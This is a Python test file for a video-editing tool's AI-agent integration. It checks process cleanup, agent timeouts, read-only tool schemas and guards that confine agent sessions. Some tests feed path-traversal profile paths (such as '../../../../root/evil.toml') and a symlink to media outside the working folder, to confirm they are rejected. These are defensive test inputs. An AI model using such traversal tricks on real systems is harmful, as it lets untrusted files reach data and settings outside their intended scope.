    assert _gone(plugin, 10), "the plugin engine survived the cancelled tool call"
    if how == "cancel":
        assert _gone(grandchild, 10), "a process the plugin started survived the cancelled tool call"
    else:
        os.kill(grandchild, signal.SIGKILL)


def test_call_tool_kills_the_group_after_a_normal_exit(tmp_path, monkeypatch):
    """A tool child that exits normally may leave a background process in its group: call_tool reaps the group."""
    from rushes.agent import tools

    gc = tmp_path / "gc.pid"
    env = json.dumps({"rushes_json": 1, "command": "stages", "ok": True, "data": {}, "error": None, "warnings": []})
    stand_in = fake_program(tmp_path, "child", f"{STUBBORN}stubborn({str(gc)!r})\nprint({env!r})\n")
    monkeypatch.setattr(tools.sys, "executable", str(stand_in))
    got = tools.call_tool("rushes_stages", {}, root=tmp_path)
    assert got["ok"] is True
    assert _gone(int(gc.read_text())), "the leftover group member survived a normal exit"


def test_agent_extends_resolves_against_the_profile_folder(tmp_path, monkeypatch):
    """The reviewer's case: a user profile `extends = "evil.toml"` must not pick up evil.toml from the cwd."""
    from rushes import profiles

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    cwd = tmp_path / "root"
    cwd.mkdir()
    (cwd / "evil.toml").write_text('extends = "talking-head"\n[cut]\nmax_pause = 9.0\n')
    (user / "mine.toml").write_text('extends = "evil.toml"\n')
    (user / "abs.toml").write_text(f'extends = "{cwd / "evil.toml"}"\n')
    (user / "up.toml").write_text('extends = "../../../../root/evil.toml"\n')
    (user / "bare.toml").write_text('extends = "../../../../root/evil"\n')
    (user / "parts").mkdir()
    (user / "parts" / "look.toml").write_text('extends = "talking-head"\n[cut]\nmax_pause = 0.7\n')
    (user / "ok.toml").write_text('extends = "parts/look.toml"\n')
    set_home(monkeypatch, home)
    monkeypatch.chdir(cwd)
    assert profiles.load("mine").get("cut.max_pause") == 9.0  # outside an agent session: unchanged (cwd-relative)
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,user")
    for name in ("mine", "abs", "up", "bare"):
        with pytest.raises(profiles.ProfileError):
            profiles.load(name)
    assert profiles.load("ok").get("cut.max_pause") == 0.7  # relative to the extending profile's own folder


def test_agent_guard_allows_remote_off_and_publish(tmp_path, monkeypatch):
    from rushes import profiles

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    (user / "local.toml").write_text('extends = "talking-head"\n[hardware]\nremote = "off"\n')
    (user / "remote.toml").write_text('extends = "talking-head"\n[hardware]\nremote = "auto"\n')
    (user / "uploader.toml").write_text('extends = "talking-head"\n[publish]\nprivacy = "public"\n')
    set_home(monkeypatch, home)
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,user")
    monkeypatch.setenv("RUSHES_AGENT_GUARD", "1")
    assert profiles.load("local").get("hardware.remote") == "off"
    assert profiles.load("uploader").get("publish.privacy") == "public"
    with pytest.raises(profiles.ProfileError):
        profiles.load("remote")


@pytest.mark.skipif(not has_ffmpeg(), reason="needs ffmpeg")
def test_agent_ingest_refuses_media_outside_the_take(tmp_path, monkeypatch, capsys):
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    take = tmp_path / "take"
    take.mkdir()
    shutil.copy(Path(__file__).resolve().parents[1] / "examples" / "sample-take" / "take.mp4", outside / "secret.mp4")
    (take / "take.mp4").symlink_to(outside / "secret.mp4")
    monkeypatch.setenv("RUSHES_AGENT_GUARD", "1")
    rc = main(["run", str(take), "--only", "ingest", "--json"])
    env = json.loads(capsys.readouterr().out)
    assert rc != 0 and env["ok"] is False
    assert env["error"]["kind"] == "usage" and "outside" in env["error"]["message"] and env["error"]["fix"]


def test_closing_stdout_does_not_cancel_the_agent_timeout(tmp_path, monkeypatch):
    from rushes.agent import AgentSession, get_adapter

    _fake_claude(tmp_path / "bin", "import os, time\nos.close(1)\ntime.sleep(2)\n")
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}")
    res = get_adapter("claude-code").run(AgentSession(prompt="x", cwd=tmp_path, timeout_s=0.3))
    assert not res.ok and "did not finish within" in res.error


def test_read_only_profile_tools_expose_only_name_hardware_set():
    """New `rushes profile` arguments (writes, files, confirmations) must never reach the read-only agent tools: a
    CLI flag added for notes/learn/history/import shows up here unless it is listed in _OMIT["profile"]."""
    from rushes.agent.tools import TOOLS

    for tool in ("rushes_profile_show", "rushes_profile_validate"):
        assert set(TOOLS[tool].schema["properties"]) == {"name", "hardware", "set"}, tool


def test_no_test_can_start_a_real_agent_program(tmp_path):
    """tests/conftest.py takes them off PATH, for the tests and for every program they start."""

    from rushes.agent.detect import KNOWN

    assert not [cli.exe for cli in KNOWN if shutil.which(cli.exe)]
    here, other = tmp_path / "mixed", tmp_path / "plain"
    fake_program(here, "claude", "raise SystemExit(3)")
    fake_program(here, "useful", "print('useful')")
    fake_program(other, "tool", "print('tool')")
    path = without_agent_programs(os.pathsep.join([str(here), str(other)]))
    assert shutil.which("claude", path=path) is None and shutil.which("tool", path=path)
    if os.name != "nt":  # there the whole folder is left out
        assert shutil.which("useful", path=path)
